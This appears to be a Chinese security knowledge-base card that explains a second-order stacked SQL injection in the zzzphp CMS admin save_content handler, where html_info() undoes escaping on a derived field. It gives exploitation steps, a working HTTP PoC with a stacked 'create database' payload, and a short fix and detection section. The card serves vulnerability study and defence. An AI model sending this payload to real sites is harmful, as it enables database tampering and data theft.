---
id: web-generic-sqli-zzzphp-save-content-pagedesc-second-order-stacked
title: zzzphp 后台 save.php save_content：c_content 转义后被 c_pagedesc 继承并 html_info 还原，db_insert 堆叠 SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: zzzphp-save-content-pagedesc-decode-second-order-stacked-sqli
tags:
- sqli
- php
- cms
- zzzphp
- second-order
- stacked
- admin-panel
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V899
  verified_at: '2026-11-17T10:06:48+08:00'
  notes: 已对照原文与13张图核对：save.php act=content 分发到 save_content(图05)、getform 取值后 c_content 引号实体化为 &#039;(图06)、第299行 c_pagedesc=empty()?leftstr(html_info(c_content),255):html_info(c_pagedesc) 派生并还原转义(图06/07)、第237行 db_insert(图08)、第243行 db_exec 与 str_replace('[dbpre]') 后 $d->exec($sql)(图08/09/10)、payload content',1,9);create database kaixinjiuhao;// 生成含堆叠语句的 INSERT(图08/10)、响应提示添加成功(图11/12)、Navicat 出现新库 kaixinjiuhao(图13)均与卡一致；原文末尾亦明确 c_title2 从 c_title 派生存在同类风险(图06 第294行)。修正：getform 转义描述改为单引号实体化为 &#039;（与图06局部变量一致）。dedup 成立：与 web-generic-sqli-htmlspecialchars-addslashes-decode-where-injection 虽同为『转义被解码还原』模式，但不同 CMS 不同函数/sink（save_content→db_insert→INSERT 值列表 vs addcache→WHERE 片段），非同一条利用链。原文未标版本，未设 affected_versions；未复跑 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-zzzphp-save-content-pagedesc-second-order-stacked/
draft: false
kb_aliases:
- zzzphp SQL注入
- save_content 注入
- c_pagedesc 二次注入
- zzzphp save.php 注入
- html_info 还原转义注入
---

## 一句话结论

zzzphp CMS 后台 `save.php?act=content` 的 `save_content()` 中，`getform()` 对 POST 的 `c_content` 做了转义，但当请求未携带 `c_pagedesc` 时，代码用 `leftstr(html_info($c_content), 255)` 从 `c_content` 派生 `c_pagedesc`——`html_info()` 把转义还原成裸引号且不再过滤；该值随后经 `db_insert()` → `db_exec()` → `PDO::exec()` 拼进 INSERT 语句并允许堆叠，攻击者可闭合括号执行任意 SQL（如建库/拖数据）。同理 `c_title2` 从 `c_title` 派生也存在同一问题。

## 原理

- 入口固定：`save.php` 按 `act` 分发，`act=content` 时调用 `save_content()`；`getform()` 从 POST 取字段并转义（如单引号实体化为 `&#039;`，图 06 局部变量可见）。
- 关键分支（第 299 行）：
  `$c_pagedesc = empty($c_pagedesc) ? leftstr(html_info($c_content), 255) : html_info($c_pagedesc);`
  —— `html_info()` 的职责是将 HTML 实体还原为原始字符；对已转义的 `c_content` 调用后，注入用的单引号/括号重新变成裸字符，转义被完全抵消。
- `c_pagedesc` 未再经过任何转义就进入 `db_insert()` 组装 INSERT 字段值列表，`db_exec()` 中仅做表前缀替换 `str_replace('[dbpre]', DB_PRE, $sql)` 后直接 `$d->exec($sql)`；PDO `exec` 在 MySQL 驱动下支持多语句，括号闭合后可堆叠任意语句。
- `c_title2` 同样从 `c_title` 经 `leftstr(html_info(...))` 派生，构成第二个等价注入点。
- 之所以成立：过滤发生在"源字段"，而实际入库的是"派生字段"，二者之间的解码函数把防护抹掉了——典型的转义/解码顺序错位二次注入。

## 触发条件

- 目标为 zzzphp CMS，攻击者已获取后台登录状态（请求需携带登录后的 admin cookie，否则执行失败）。
- 后台目录名可自定义（原文安装后为 admin264 之类），需要先得知。
- 数据库账号允许 INSERT 及堆叠语句（原文 MySQL 环境）。
- `c_pagedesc`（或 `c_title2`）字段在 POST 中不传值，触发从 `c_content`/`c_title` 派生。

## 利用步骤

1. 登录后台，取得 cookie（含 `zzz_adminname`、`zzz_adminpass` 等）。
2. POST 到 `<后台目录>/save.php?act=content`，表单携带 `c_sid`、`c_color`、`c_type`、`c_title`、`c_content` 等常规字段。
3. `c_content` 填入闭合+堆叠 payload：`content',1,9);create database kaixinjiuhao;//`，其余字段提供合法值使字段数匹配，且**不要**提交 `c_pagedesc`。
4. 服务端用派生的 `c_pagedesc` 拼出 INSERT 语句，`//` 注释掉尾部，堆叠语句执行；响应返回"添加成功"，数据库中出现新库，证明注入成功。
5. 替换堆叠语句为查询/拖库/写文件等（受数据库权限限制）。

## PoC

```http
POST /admin264/save.php?act=content HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<admin session>; zzz_adminname=<...>; zzz_adminpass=<...>; ...

c_sid=1&c_color=blue&c_type=site&c_title=title&c_content=content',1,9);create database kaixinjiuhao;//
```

拼接后的 INSERT 值列表形如 `'content',1,9);create database kaixinjiuhao;//',...`，`//` 注释掉余下字段，堆叠语句执行。

## 变体与关联

- 变体：`c_title`/`c_title2` 为同一模式；任何"`empty($x) ? html_info($source) : html_info($x)`"式派生字段都可能还原转义。
- 关联：[[web-generic-sqli-htmlspecialchars-addslashes-decode-where-injection]]——同为"转义后被解码还原"导致引号逃逸，但该卡为 FrPHP 的 sqls→WHERE 链，与本卡不同 CMS、不同 sink，仅模式相似。
- 关联：[[web-generic-sqli-second-order-injection]]（二次注入通用原理）。

## 检测与防御

- 修复：`html_info()` 之后重新转义再入 SQL，或对派生字段与源字段统一走参数化查询；禁止字符串拼接 INSERT。
- 防御：后台高危接口二次鉴权与审计；数据库账号最小权限，关闭堆叠执行（mysqli/PDO 多语句）。
- 检测：`save.php?act=content` 请求中 `c_content` 含引号、括号、分号、注释符且缺少 `c_pagedesc` 字段；SQL 日志出现 `;create`/`;select` 等堆叠片段；响应报"添加成功"但库表结构异常。
